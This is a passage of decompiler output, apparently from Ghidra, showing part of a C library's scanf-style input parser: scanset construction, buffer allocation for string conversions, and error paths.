            goto LAB_00423b15;
          }
        }
        pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
        pppppppuVar39 = (uint *******)local_478._0_8_;
        if (uVar38 == 0) {
          local_650 = (uint *******)CONCAT44(local_650._4_4_,(int)uVar29);
          goto LAB_00423b15;
        }
        uVar11 = uVar38;
        if ((int)uVar15 != 0x10) break;
LAB_00423ae3:
        uVar10 = (uint)uVar29;
        if ((*(byte *)(local_680[0xd] + 1 + (long)(int)uVar10 * 2) & 0x10) == 0) goto LAB_00423b00;
      }
    }
    if (((int)uVar15 != 10) || ((int)local_6b8 == 0)) {
LAB_00423b00:
      local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar10);
      uVar38 = uVar11;
      goto LAB_00423b15;
    }
    uVar11 = 0x7fffffff;
    if (-1 < (int)uVar38) {
      uVar11 = uVar38;
    }
    pppppppuVar41 = local_6c0;
    if (uVar10 == *(byte *)local_6c0) {
      local_688 = (uint *******)CONCAT44(local_688._4_4_,uVar38);
      local_678 = (uint *******)CONCAT44(local_678._4_4_,10);
      pppppppuVar30 = local_6c0;
      do {
        if (pppppppuVar39 == (uint *******)local_478._8_8_) {
          if (pppppppuVar39 != (uint *******)0x0) {
            local_670 = local_468;
            *(undefined8 *)(puVar34 + -8) = 0x42423c;
            local_650 = pppppppuVar31;
            cVar9 = FUN_0043e330(local_6b0);
            pppppppuVar31 = local_650;
            if (cVar9 == '\0') {
              local_478 = (undefined1  [16])0x0;
              goto LAB_004241be;
            }
            local_478._8_8_ = (byte *)(local_460 + (long)local_468);
            local_478._0_8_ =
                 (byte *)((long)local_468 + ((long)pppppppuVar39 - (long)local_670) + 1);
            *(byte *)((long)local_468 + ((long)pppppppuVar39 - (long)local_670)) = (byte)uVar29;
            bVar8 = *(byte *)((long)pppppppuVar30 + 1);
            goto joined_r0x004241c5;
          }
          if (*(byte *)((long)pppppppuVar30 + 1) == 0) goto LAB_004244ea;
        }
        else {
          local_478._0_8_ = (byte *)((long)pppppppuVar39 + 1);
          *(byte *)pppppppuVar39 = (byte)uVar29;
LAB_004241be:
          bVar8 = *(byte *)((long)pppppppuVar30 + 1);
joined_r0x004241c5:
          if (bVar8 == 0) goto LAB_00424290;
        }
        pppppppuVar41 = (uint *******)((long)pppppppuVar30 + 1);
        if (uVar11 == 0) {
          uVar15 = (ulong)local_678 & 0xffffffff;
          if ((uint *******)local_478._0_8_ == (uint *******)0x0) goto LAB_004244ea;
          uVar38 = (uint)local_688;
          if (local_6c0 < pppppppuVar41) {
            local_478._0_8_ = local_478._0_8_ - ((long)pppppppuVar41 - (long)local_6c0);
            goto LAB_00427974;
          }
          if ((uint *******)local_478._0_8_ == local_468) {
            local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
            goto LAB_0042477a;
          }
          pppppppuVar39 = (uint *******)local_478._0_8_;
          if (local_478._0_8_ - (long)local_468 != 1) goto LAB_0042454d;
          local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
          goto LAB_004249b4;
        }
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          uVar29 = (ulong)*(byte *)ppppppuVar17;
        }
        else {
          *(undefined8 *)(puVar34 + -8) = 0x4242c7;
          local_650 = pppppppuVar31;
          uVar38 = FUN_00430d40(pppppppuVar31);
          uVar29 = (ulong)uVar38;
          pppppppuVar31 = local_650;
          if (uVar38 == 0xffffffff) {
            uVar29 = 0xffffffff;
            uVar15 = (ulong)local_678 & 0xffffffff;
            local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
            pppppppuVar39 = (uint *******)local_478._0_8_;
            uVar38 = (uint)local_688;
            break;
          }
        }
        pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
        uVar11 = uVar11 - 1;
        if ((uint)*(byte *)pppppppuVar41 != (uint)uVar29) goto LAB_00424290;
        pppppppuVar30 = pppppppuVar41;
        pppppppuVar39 = (uint *******)local_478._0_8_;
      } while( true );
    }
LAB_00424310:
    pppppppuVar30 = local_468;
    uVar14 = (undefined4)uVar15;
    iVar12 = (int)uVar29;
    if (pppppppuVar39 != (uint *******)0x0) {
      bVar8 = (byte)uVar29;
      if (*(byte *)pppppppuVar41 == 0) {
        if (0 < (int)uVar38) {
          local_478._0_8_ = (uint *******)((long)pppppppuVar39 + -1);
          pppppppuVar41 = (uint *******)local_478._8_8_;
          if ((uint *******)((long)pppppppuVar39 + -1) == (uint *******)local_478._8_8_)
          goto LAB_004245e1;
          local_478._0_8_ = pppppppuVar39;
          *(byte *)((long)pppppppuVar39 + -1) = bVar8;
          goto LAB_00424357;
        }
        local_478._0_8_ = (uint *******)((long)pppppppuVar39 + -1);
        if ((uint *******)((long)pppppppuVar39 + -1) != (uint *******)local_478._8_8_) {
          local_478._0_8_ = pppppppuVar39;
          *(byte *)((long)pppppppuVar39 + -1) = bVar8;
          goto LAB_00424362;
        }
        local_678 = (uint *******)CONCAT44(local_678._4_4_,uVar14);
        local_670 = (uint *******)local_478._8_8_;
        local_650 = (uint *******)CONCAT71(local_650._1_7_,bVar8);
        *(undefined8 *)(puVar34 + -8) = 0x424a42;
        local_688 = pppppppuVar31;
        cVar9 = FUN_0043e330(&local_468);
        bVar8 = (byte)local_650;
        uVar15 = (ulong)local_678 & 0xffffffff;
        uVar11 = uVar38;
        if (cVar9 != '\0') goto LAB_00424635;
        local_478 = (undefined1  [16])0x0;
        pppppppuVar31 = local_688;
        goto LAB_00424362;
      }
      local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
      if (local_6c0 < pppppppuVar41) {
        local_478._0_8_ = (long)pppppppuVar39 - ((long)pppppppuVar41 - (long)local_6c0);
        if (iVar12 != -1) {
          local_650 = (uint *******)((long)pppppppuVar42 + -1);
          local_678 = (uint *******)CONCAT44(local_678._4_4_,uVar14);
          local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
          *(undefined8 *)(puVar34 + -8) = 0x429831;
          FUN_00431cd0(pppppppuVar31,uVar29 & 0xff);
          uVar15 = (ulong)local_678 & 0xffffffff;
          pppppppuVar42 = local_650;
          uVar38 = (uint)local_670;
        }
LAB_00427974:
        pppppppuVar39 = (uint *******)((long)pppppppuVar41 + -1);
        pppppppuVar30 = pppppppuVar39;
        if (local_6c0 < pppppppuVar39) {
          do {
            local_650 = pppppppuVar41;
            local_670 = pppppppuVar30;
            bVar8 = *(byte *)pppppppuVar39;
            pppppppuVar39 = (uint *******)((long)pppppppuVar39 + -1);
            *(undefined8 *)(puVar34 + -8) = 0x4279ac;
            FUN_00431cd0(pppppppuVar31,bVar8);
            pppppppuVar30 = local_670;
            pppppppuVar41 = local_650;
          } while (local_6c0 != pppppppuVar39);
          pppppppuVar39 =
               (uint *******)((byte *)((long)local_670 + (long)local_6c0 + 1) + -(long)local_650);
          pppppppuVar42 =
               (uint *******)((long)pppppppuVar42 + ((long)((long)local_6c0 + 1) - (long)local_650))
          ;
        }
        local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)pppppppuVar39);
        pppppppuVar39 = (uint *******)local_478._0_8_;
        goto LAB_00423b15;
      }
      goto LAB_00423b21;
    }
  }
LAB_004244ea:
  *(undefined4 *)(in_FS_OFFSET + -0x18) = 0xc;
LAB_00423c81:
  local_68c = -1;
  pppppppuVar41 = local_668;
  ppcVar43 = local_660;
  iVar12 = local_68c;
  goto switchD_00423364_default;
code_r0x00423842:
  if (0xccccccc < (int)uVar10) {
LAB_0042384a:
    pbVar18 = (byte *)((long)pppppppuVar30 + 1);
    pppppppuVar30 = (uint *******)((long)pppppppuVar30 + 1);
    if (*pbVar18 - 0x30 < 10) {
LAB_0042386c:
      bVar46 = *(byte *)((long)pppppppuVar30 + 1);
      pbVar18 = (byte *)((long)pppppppuVar30 + 2);
      while (bVar46 - 0x30 < 10) {
        bVar46 = *pbVar18;
        pbVar18 = pbVar18 + 1;
      }
    }
    goto LAB_00422ccb;
  }
  goto LAB_0042380e;
LAB_00422ccb:
  *(undefined4 *)(in_FS_OFFSET + -0x18) = 0x16;
  goto switchD_00423364_default;
LAB_00422bd9:
  pppppppuVar30 = (uint *******)0xffffffffffffffe8;
  if (iVar12 == 4) goto LAB_00422bde;
  if ((*(byte *)(local_680[0xd] + -1) & 0x20) == 0) goto LAB_0042333a;
LAB_00422bd5:
  iVar12 = *(int *)(in_FS_OFFSET + -0x18);
  goto LAB_00422bd9;
LAB_0042333a:
  *(uint *)(in_FS_OFFSET + -0x18) = (uint)local_678;
  pppppppuVar41 = local_668;
  ppcVar43 = local_660;
  iVar12 = local_68c;
  switch(uVar11 - 0x25 & 0xff) {
  case 0:
    *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
    goto LAB_004227e2;
  case 1:
  case 2:
  case 3:
  case 4:
  case 5:
  case 6:
  case 7:
  case 8:
  case 9:
  case 10:
  case 0xb:
  case 0xc:
  case 0xd:
  case 0xe:
  case 0xf:
  case 0x10:
  case 0x11:
  case 0x12:
  case 0x13:
  case 0x14:
  case 0x15:
  case 0x16:
  case 0x17:
  case 0x18:
  case 0x19:
  case 0x1a:
  case 0x1b:
  case 0x1d:
  case 0x1f:
  case 0x23:
  case 0x24:
  case 0x25:
  case 0x26:
  case 0x27:
  case 0x28:
  case 0x29:
  case 0x2a:
  case 0x2b:
  case 0x2c:
  case 0x2d:
  case 0x2f:
  case 0x30:
  case 0x31:
  case 0x32:
  case 0x34:
  case 0x35:
  case 0x37:
  case 0x38:
  case 0x39:
  case 0x3a:
  case 0x3b:
  case 0x43:
  case 0x45:
  case 0x46:
  case 0x47:
  case 0x48:
  case 0x4c:
  case 0x4d:
  case 0x4f:
  case 0x51:
  case 0x52:
    goto switchD_00423364_default;
  case 0x1c:
  case 0x20:
  case 0x21:
  case 0x22:
  case 0x33:
  case 0x3c:
  case 0x3d:
  case 0x3f:
  case 0x40:
  case 0x41:
  case 0x42:
  case 0x44:
  case 0x4a:
  case 0x4b:
  case 0x50:
  case 0x53:
LAB_00423c67:
    *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
    goto LAB_00423c71;
  case 0x1e:
    if (uVar38 == 0xffffffff) {
      if ((local_690 & 8) != 0) break;
      local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
      uVar38 = 1;
LAB_00422fa8:
      uVar15 = (ulong)(local_690 & 0x2100);
      pppppppuVar41 = local_668;
      ppcVar43 = local_660;
      iVar12 = local_68c;
      if ((local_690 & 0x2100) == 0) {
        if (local_6a8 == 0) {
          if ((uint)local_600 < 0x30) {
            uVar29 = local_600 & 0xffffffff;
            local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
            plVar21 = (long *)(uVar29 + local_5f0);
          }
          else {
            plVar21 = plStack_5f8;
            plStack_5f8 = plStack_5f8 + 1;
          }
        }
        else {
          _local_598 = *local_6f8;
          local_588._0_8_ = *(long *)local_6f8[1];
          iVar13 = local_6a8 - 1;
          uVar11 = (uint)*(undefined8 *)*local_6f8;
          if (iVar13 != 0) {
            bVar45 = false;
            uVar10 = uVar11;
            do {
              if (0x2f < uVar10) {
                plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                if (iVar13 != 1) {
                  plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1) * 8);
                }
                local_598 = (undefined1  [8])*(undefined8 *)*local_6f8;
                if (!bVar45) goto LAB_00428434;
                local_598._0_4_ = uVar10;
                goto LAB_00428079;
              }
              uVar10 = uVar10 + 8;
              bVar45 = true;
              iVar13 = iVar13 + -1;
            } while (iVar13 != 0);
            local_598._0_4_ = uVar10;
            uVar11 = uVar10;
          }
LAB_00428434:
          if (uVar11 < 0x30) {
            plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
            local_598._0_4_ = uVar11 + 8;
          }
          else {
LAB_00428079:
            plVar21 = plStack_590;
            plStack_590 = plStack_590 + 1;
          }
        }
        local_6e0 = (uint *******)*plVar21;
        if (local_6e0 == (uint *******)0x0) goto switchD_00423364_default;
        goto LAB_0042307f;
      }
      if (local_6a8 == 0) {
        if ((uint)local_600 < 0x30) {
          uVar15 = local_600 & 0xffffffff;
          local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
          plVar21 = (long *)(uVar15 + local_5f0);
        }
        else {
          plVar21 = plStack_5f8;
          plStack_5f8 = plStack_5f8 + 1;
        }
      }
      else {
        _local_598 = *local_6f8;
        local_588._0_8_ = *(long *)local_6f8[1];
        iVar13 = local_6a8 - 1;
        uVar11 = (uint)*(undefined8 *)*local_6f8;
        if (iVar13 != 0) {
          bVar45 = false;
          uVar10 = uVar11;
          do {
            if (0x2f < uVar10) {
              plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
              if (iVar13 != 1) {
                plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1) * 8);
              }
              local_598 = (undefined1  [8])*(undefined8 *)*local_6f8;
              if (!bVar45) goto LAB_004270fb;
              local_598._0_4_ = uVar10;
              goto LAB_004264da;
            }
            uVar10 = uVar10 + 8;
            bVar45 = true;
            iVar13 = iVar13 + -1;
          } while (iVar13 != 0);
          local_598._0_4_ = uVar10;
          uVar11 = uVar10;
        }
LAB_004270fb:
        if (uVar11 < 0x30) {
          plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
          local_598._0_4_ = uVar11 + 8;
        }
        else {
LAB_004264da:
          plVar21 = plStack_590;
          plStack_590 = plStack_590 + 1;
        }
      }
      plVar21 = (long *)*plVar21;
      local_6a0 = plVar21;
      if (plVar21 == (long *)0x0) goto switchD_00423364_default;
      local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
      uVar11 = 0x400;
      if ((int)uVar38 < 0x401) {
        uVar11 = uVar38;
      }
      *(undefined8 *)(puVar34 + -8) = 0x423024;
      local_6e0 = (uint *******)FUN_0043c4b0((long)(int)uVar11 * 4);
      *plVar21 = (long)local_6e0;
      if (local_6e0 == (uint *******)0x0) {
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = -1;
        if ((local_690 & 0x2000) == 0) {
          iVar12 = local_68c;
        }
        goto switchD_00423364_default;
      }
      if (local_700 == (ulong *)0x0) {
LAB_00425a8d:
        puVar27 = puVar34 + -0x120;
        *(undefined8 *)(puVar34 + -8) = *(undefined8 *)(puVar34 + -8);
        uVar29 = 1;
        puVar22 = (ulong *)((ulong)(puVar34 + -0x111) & 0xfffffffffffffff0);
        *puVar22 = 0;
        puVar22[1] = (ulong)local_700;
        uVar19 = 0;
        local_700 = puVar22;
      }
      else {
        uVar19 = *local_700;
        uVar29 = uVar19 + 1;
        puVar27 = puVar34;
        if (uVar19 == 0x20) goto LAB_00425a8d;
      }
      uVar15 = 0;
      *local_700 = uVar29;
      local_700[uVar19 + 2] = (ulong)local_6a0;
      puVar34 = puVar27;
      local_6e8 = (uint *******)(long)(int)uVar11;
      uVar38 = (uint)local_670;
      goto LAB_0042307f;
    }
    if ((local_690 & 8) == 0) {
      local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
      goto LAB_00422fa8;
    }
    break;
  case 0x2e:
switchD_00423364_caseD_2e:
    if ((local_690 & 8) == 0) {
      local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
      goto LAB_00422d95;
    }
    goto LAB_004296ce;
  case 0x36:
    local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
LAB_00423f29:
    local_688 = (uint *******)(CONCAT44(local_688._4_4_,local_690) & 0xffffffff00000008);
    uVar11 = local_690 & 1;
    pppppppuVar41 = local_668;
    ppcVar43 = local_660;
    iVar12 = local_68c;
    if (uVar11 == 0) {
      if ((uint)local_688 == 0) {
        if ((local_690 & 0x2100) == 0) {
          if (local_6a8 == 0) {
            if ((uint)local_600 < 0x30) {
              uVar15 = local_600 & 0xffffffff;
              local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
              plVar21 = (long *)(uVar15 + local_5f0);
            }
            else {
              plVar21 = plStack_5f8;
              plStack_5f8 = plStack_5f8 + 1;
            }
            local_6d8 = (uint *******)*plVar21;
            pppppppuVar42 = local_6d8;
          }
          else {
            uVar15 = *(ulong *)*local_6f8;
            local_588._0_8_ = *(long *)local_6f8[1];
            local_598._0_4_ = (undefined4)uVar15;
            uVar10 = local_598._0_4_;
            iVar13 = local_6a8 - 1;
            _local_598 = *local_6f8;
            if (iVar13 != 0) {
              uVar29 = uVar15 & 0xffffffff;
              bVar45 = false;
              do {
                uVar35 = (uint)uVar29;
                if (0x2f < uVar35) {
                  plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                  if (iVar13 != 1) {
                    plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1) * 8);
                  }
                  local_598 = (undefined1  [8])uVar15;
                  if (!bVar45) goto LAB_0042b735;
                  break;
                }
                uVar29 = (ulong)(uVar35 + 8);
                bVar45 = true;
                iVar13 = iVar13 + -1;
                uVar35 = uVar35 + 8;
              } while (iVar13 != 0);
              uVar10 = uVar35;
              local_598._0_4_ = uVar10;
            }
LAB_0042b735:
            if (uVar10 < 0x30) {
              plVar21 = (long *)((ulong)uVar10 + *(long *)local_6f8[1]);
              local_598._0_4_ = uVar10 + 8;
            }
            else {
              plVar21 = plStack_590;
              plStack_590 = plStack_590 + 1;
            }
            local_6d8 = (uint *******)*plVar21;
            pppppppuVar42 = local_6d8;
          }
          goto joined_r0x0042762f;
        }
        if (local_6a8 == 0) {
          if ((uint)local_600 < 0x30) {
            uVar15 = local_600 & 0xffffffff;
            local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
            plVar21 = (long *)(uVar15 + local_5f0);
          }
          else {
            plVar21 = plStack_5f8;
            plStack_5f8 = plStack_5f8 + 1;
          }
          plVar21 = (long *)*plVar21;
        }
        else {
          _local_598 = *local_6f8;
          local_588._0_8_ = *(long *)local_6f8[1];
          iVar13 = local_6a8 - 1;
          uVar11 = (uint)*(undefined8 *)*local_6f8;
          if (iVar13 != 0) {
            bVar45 = false;
            uVar10 = uVar11;
            do {
              if (0x2f < uVar10) {
                plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                if (iVar13 != 1) {
                  plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1) * 8);
                }
                local_598 = (undefined1  [8])*(undefined8 *)*local_6f8;
                if (!bVar45) goto LAB_0042b4fa;
                local_598._0_4_ = uVar10;
                goto LAB_00427696;
              }
              uVar10 = uVar10 + 8;
              bVar45 = true;
              iVar13 = iVar13 + -1;
            } while (iVar13 != 0);
            local_598._0_4_ = uVar10;
            uVar11 = uVar10;
          }
LAB_0042b4fa:
          if (uVar11 < 0x30) {
            plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
            local_598._0_4_ = uVar11 + 8;
          }
          else {
LAB_00427696:
            plVar21 = plStack_590;
            plStack_590 = plStack_590 + 1;
          }
          plVar21 = (long *)*plVar21;
        }
        local_6a0 = plVar21;
        if (plVar21 == (long *)0x0) goto switchD_00423364_default;
        local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
        local_678 = (uint *******)(CONCAT44(local_678._4_4_,local_690) & 0xffffffff00000001);
        *(undefined8 *)(puVar34 + -8) = 0x424d25;
        local_6b0 = pppppppuVar28;
        local_6d8 = (uint *******)FUN_0043c4b0(100);
        *plVar21 = (long)local_6d8;
        if (local_6d8 == (uint *******)0x0) {
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = -1;
          if ((local_690 & 0x2000) == 0) {
            iVar12 = local_68c;
          }
          goto switchD_00423364_default;
        }
        uVar11 = (uint)local_678;
        uVar38 = (uint)local_670;
        if ((local_700 == (ulong *)0x0) || (uVar15 = *local_700, uVar15 == 0x20)) goto LAB_00424d83;
LAB_00424001:
        uVar29 = uVar15 + 1;
        puVar27 = puVar34;
LAB_00424005:
        *local_700 = uVar29;
        local_700[uVar15 + 2] = (ulong)local_6a0;
        local_6e8 = (uint *******)0x64;
        pppppppuVar28 = local_6b0;
        puVar34 = puVar27;
      }
    }
    else if ((local_690 & 8) == 0) {
      if ((local_690 & 0x2100) != 0) {
        if (local_6a8 == 0) {
          if ((uint)local_600 < 0x30) {
            uVar15 = local_600 & 0xffffffff;
            local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
            plVar21 = (long *)(uVar15 + local_5f0);
          }
          else {
            plVar21 = plStack_5f8;
            plStack_5f8 = plStack_5f8 + 1;
          }
          plVar21 = (long *)*plVar21;
        }
        else {
          _local_598 = *local_6f8;
          local_588._0_8_ = *(long *)local_6f8[1];
          iVar13 = local_6a8 - 1;
          uVar11 = (uint)*(undefined8 *)*local_6f8;
          if (iVar13 != 0) {
            bVar45 = false;
            uVar10 = uVar11;
            do {
              if (0x2f < uVar10) {
                plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                if (iVar13 != 1) {
                  plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1) * 8);
                }
                local_598 = (undefined1  [8])*(undefined8 *)*local_6f8;
                if (!bVar45) goto LAB_004294fa;
                local_598._0_4_ = uVar10;
                goto LAB_0042742f;
              }
              uVar10 = uVar10 + 8;
              bVar45 = true;
              iVar13 = iVar13 + -1;
            } while (iVar13 != 0);
            local_598._0_4_ = uVar10;
            uVar11 = uVar10;
          }
LAB_004294fa:
          if (uVar11 < 0x30) {
            plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
            local_598._0_4_ = uVar11 + 8;
          }
          else {
LAB_0042742f:
            plVar21 = plStack_590;
            plStack_590 = plStack_590 + 1;
          }
          plVar21 = (long *)*plVar21;
        }
        local_6a0 = plVar21;
        if (plVar21 == (long *)0x0) goto switchD_00423364_default;
        local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
        local_678 = (uint *******)(CONCAT44(local_678._4_4_,local_690) & 0xffffffff00000001);
        *(undefined8 *)(puVar34 + -8) = 0x423fbc;
        local_6b0 = pppppppuVar28;
        local_6e0 = (uint *******)FUN_0043c4b0(400);
        *plVar21 = (long)local_6e0;
        if (local_6e0 == (uint *******)0x0) {
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = -1;
          if ((local_690 & 0x2000) == 0) {
            iVar12 = local_68c;
          }
          goto switchD_00423364_default;
        }
        uVar11 = (uint)local_678;
        uVar38 = (uint)local_670;
        if ((local_700 != (ulong *)0x0) && (uVar15 = *local_700, uVar15 != 0x20)) goto LAB_00424001;
LAB_00424d83:
        puVar27 = puVar34 + -0x120;
        *(undefined8 *)(puVar34 + -8) = *(undefined8 *)(puVar34 + -8);
        uVar29 = 1;
        puVar22 = (ulong *)((ulong)(puVar34 + -0x111) & 0xfffffffffffffff0);
        *puVar22 = 0;
        puVar22[1] = (ulong)local_700;
        uVar15 = 0;
        local_700 = puVar22;
        goto LAB_00424005;
      }
      if (local_6a8 == 0) {
        if ((uint)local_600 < 0x30) {
          uVar15 = local_600 & 0xffffffff;
          local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
          plVar21 = (long *)(uVar15 + local_5f0);
        }
        else {
          plVar21 = plStack_5f8;
          plStack_5f8 = plStack_5f8 + 1;
        }
        local_6e0 = (uint *******)*plVar21;
        pppppppuVar42 = local_6e0;
      }
      else {
        uVar15 = *(ulong *)*local_6f8;
        local_588._0_8_ = *(long *)local_6f8[1];
        local_598._0_4_ = (undefined4)uVar15;
        uVar10 = local_598._0_4_;
        iVar13 = local_6a8 - 1;
        _local_598 = *local_6f8;
        if (iVar13 != 0) {
          uVar29 = uVar15 & 0xffffffff;
          bVar45 = false;
          do {
            uVar35 = (uint)uVar29;
            if (0x2f < uVar35) {
              plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
              if (iVar13 != 1) {
                plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1) * 8);
              }
              local_598 = (undefined1  [8])uVar15;
              if (!bVar45) goto LAB_0042ac11;
              break;
            }
            uVar29 = (ulong)(uVar35 + 8);
            bVar45 = true;
            iVar13 = iVar13 + -1;
            uVar35 = uVar35 + 8;
          } while (iVar13 != 0);
          uVar10 = uVar35;
          local_598._0_4_ = uVar10;
        }
LAB_0042ac11:
        if (uVar10 < 0x30) {
          plVar21 = (long *)((ulong)uVar10 + *(long *)local_6f8[1]);
          local_598._0_4_ = uVar10 + 8;
        }
        else {
          plVar21 = plStack_590;
          plStack_590 = plStack_590 + 1;
        }
        local_6e0 = (uint *******)*plVar21;
        pppppppuVar42 = local_6e0;
      }
joined_r0x0042762f:
      if (pppppppuVar42 == (uint *******)0x0) goto switchD_00423364_default;
    }
    pppppppuVar41 = local_678;
    local_678 = (uint *******)((ulong)local_678 & 0xffffffffffffff00);
    if (*(byte *)((long)pppppppuVar28 + 1) == 0x5e) {
      local_658 = (uint *******)((long)pppppppuVar28 + 2);
      local_678._1_7_ = SUB87(pppppppuVar41,1);
      local_678 = (uint *******)CONCAT71(local_678._1_7_,1);
    }
    local_6b0 = (uint *******)CONCAT44(local_6b0._4_4_,uVar11);
    local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
    *(undefined8 *)(puVar34 + -8) = 0x424069;
    cVar9 = FUN_0043e3f0(&local_468,0x100,1);
    uVar15 = (ulong)local_670 & 0xffffffff;
    if (cVar9 == '\0') goto LAB_0042733c;
    *local_468 = (uint ******)0x0;
    local_468[0x1f] = (uint ******)0x0;
    puVar24 = (undefined8 *)((ulong)(local_468 + 1) & 0xfffffffffffffff8);
    for (uVar29 = (ulong)(((int)local_468 -
                          (int)(undefined8 *)((ulong)(local_468 + 1) & 0xfffffffffffffff8)) + 0x100U
                         >> 3); uVar29 != 0; uVar29 = uVar29 - 1) {
      *puVar24 = 0;
      puVar24 = puVar24 + (ulong)bVar46 * -2 + 1;
    }
    bVar8 = *(byte *)local_658;
    uVar29 = (ulong)bVar8;
    if ((bVar8 == 0x5d) || (bVar8 == 0x2d)) {
      *(byte *)((long)local_468 + uVar29) = 1;
      uVar29 = (ulong)*(byte *)((long)local_658 + 1);
      local_658 = (uint *******)((long)local_658 + 1);
    }
    bVar8 = (byte)uVar29;
    pppppppuVar42 = local_658;
joined_r0x004240cd:
    pppppppuVar41 = local_668;
    ppcVar43 = local_660;
    iVar12 = local_68c;
    if (bVar8 == 0) goto switchD_00423364_default;
    pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
    if ((char)uVar29 != ']') {
      for (; (((char)uVar29 == '-' && (bVar8 = *(byte *)pppppppuVar42, bVar8 != 0)) &&
             (bVar8 != 0x5d)); pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1)) {
        bVar1 = *(byte *)((long)pppppppuVar42 + -2);
        uVar19 = (ulong)bVar1;
        if (bVar8 < bVar1) break;
        if (bVar1 < bVar8) goto LAB_00424126;
        uVar29 = (ulong)bVar8;
      }
      *(byte *)((long)local_468 + uVar29) = 1;
      bVar8 = *(byte *)pppppppuVar42;
      goto LAB_004240ee;
    }
    local_658 = pppppppuVar42;
    if ((uint)local_6b0 == 0) {
      if ((uint)local_650 == -1) {
        *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
LAB_0042a5be:
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
        if (local_68c != 0) goto switchD_00423364_default;
LAB_0042733c:
        local_68c = -1;
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
        goto switchD_00423364_default;
      }
      ppppppuVar17 = pppppppuVar31[1];
      if (ppppppuVar17 < pppppppuVar31[2]) {
        pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
        local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
        uVar14 = 0;
      }
      else {
        *(undefined8 *)(puVar34 + -8) = 0x42a593;
        iVar12 = FUN_00430d40(pppppppuVar31);
        uVar15 = (ulong)local_670 & 0xffffffff;
        local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
        uVar14 = (uint)local_6b0;
        if (iVar12 == -1) goto LAB_0042a5be;
      }
      ppcVar43 = local_660;
      pppppppuVar41 = local_668;
      if ((byte)local_678 == *(byte *)((long)local_468 + (long)(int)(uint)local_650)) {
        *(undefined8 *)(puVar34 + -8) = 0x42a611;
        FUN_00431cd0(local_698,(ulong)local_650 & 0xff);
        iVar12 = local_68c;
        goto switchD_00423364_default;
      }
      local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar14);
      uVar29 = (ulong)local_650 & 0xffffffff;
      uVar11 = local_690 & 0x2100;
      pppppppuVar41 = local_6d8;
      pppppppuVar42 = pppppppuVar39;
      local_6b0 = pppppppuVar39;
      do {
        pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
        if ((uint)local_688 == 0) {
          *(byte *)pppppppuVar41 = (byte)uVar29;
          if (uVar11 == 0) {
            pppppppuVar41 = (uint *******)((long)pppppppuVar41 + 1);
          }
          else {
            pppppppuVar41 = (uint *******)((long)pppppppuVar41 + 1);
            lVar40 = *local_6a0;
            if (pppppppuVar41 == (uint *******)(lVar40 + (long)local_6e8)) {
              pppppppuVar39 = (uint *******)((long)local_6e8 * 2);
              local_650 = pppppppuVar31;
              while( true ) {
                *(undefined8 *)(puVar34 + -8) = 0x426a28;
                lVar40 = FUN_0043cd50(lVar40,pppppppuVar39);
                if (lVar40 != 0) break;
                if (pppppppuVar39 <= (uint *******)((long)local_6e8 + 1)) {
                  local_698 = local_650;
                  if ((local_690 & 0x2000) != 0) goto LAB_0042733c;
                  *(byte *)(*local_6a0 + -1 + (long)local_6e8) = 0;
